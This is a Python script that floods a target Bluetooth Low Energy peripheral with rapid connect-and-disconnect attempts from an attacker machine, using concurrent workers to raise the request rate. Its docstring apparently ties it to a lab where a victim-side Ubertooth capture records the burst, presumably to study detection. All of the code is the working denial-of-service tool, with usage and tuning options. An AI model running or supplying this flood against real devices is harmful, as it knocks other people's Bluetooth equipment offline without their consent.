#!/usr/bin/env python3
"""
conn_flood.py  --  BLE Connection Request Flood (DoS).

Run on the ATTACKER PC (Linux + BlueZ). Hammers a target peripheral with rapid
connect / disconnect attempts. Each attempt puts a CONNECT_IND (and the scan
traffic before it) on the air, which the victim-side Ubertooth capture picks up
as a burst in packet rate and scan/connection activity.

    sudo python3 conn_flood.py --target AA:BB:CC:DD:EE:FF --duration 60 --workers 4

--workers runs several connect loops concurrently to raise the request rate.
Stop early with Ctrl+C.
"""

import argparse
import asyncio
import time

from bleak import BleakClient


async def worker(wid, target, adapter, end, stats):
    """Repeatedly connect and immediately drop until the deadline."""
    while time.time() < end:
        try:
            async with BleakClient(target, adapter=adapter, timeout=3.0):
                stats["ok"] += 1        # a connection completed, then we drop it
        except Exception:
            stats["fail"] += 1          # refused / timed out -- still a request on air
        stats["attempts"] += 1


async def main():
    ap = argparse.ArgumentParser(description="BLE connection request flood")
    ap.add_argument("--target", required=True, help="victim MAC, e.g. AA:BB:CC:DD:EE:FF")
    ap.add_argument("--duration", type=int, default=60, help="seconds to flood")
    ap.add_argument("--workers", type=int, default=4,
                    help="concurrent connect loops (higher = heavier flood)")
    ap.add_argument("--adapter", default="hci0", help="local BLE adapter")
    args = ap.parse_args()

    stats = {"attempts": 0, "ok": 0, "fail": 0}
    end = time.time() + args.duration

    print(f"[*] Connection-flooding {args.target} via {args.adapter} for "
          f"{args.duration}s with {args.workers} workers. Ctrl+C to stop.")
    tasks = [
        asyncio.create_task(worker(i, args.target, args.adapter, end, stats))
        for i in range(args.workers)
    ]
    try:
        await asyncio.gather(*tasks)
    except (KeyboardInterrupt, asyncio.CancelledError):
        print("\n[*] Interrupted.")
        for t in tasks:
            t.cancel()
    finally:
        print(f"[*] Done. attempts={stats['attempts']} "
              f"connected={stats['ok']} failed={stats['fail']}")


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
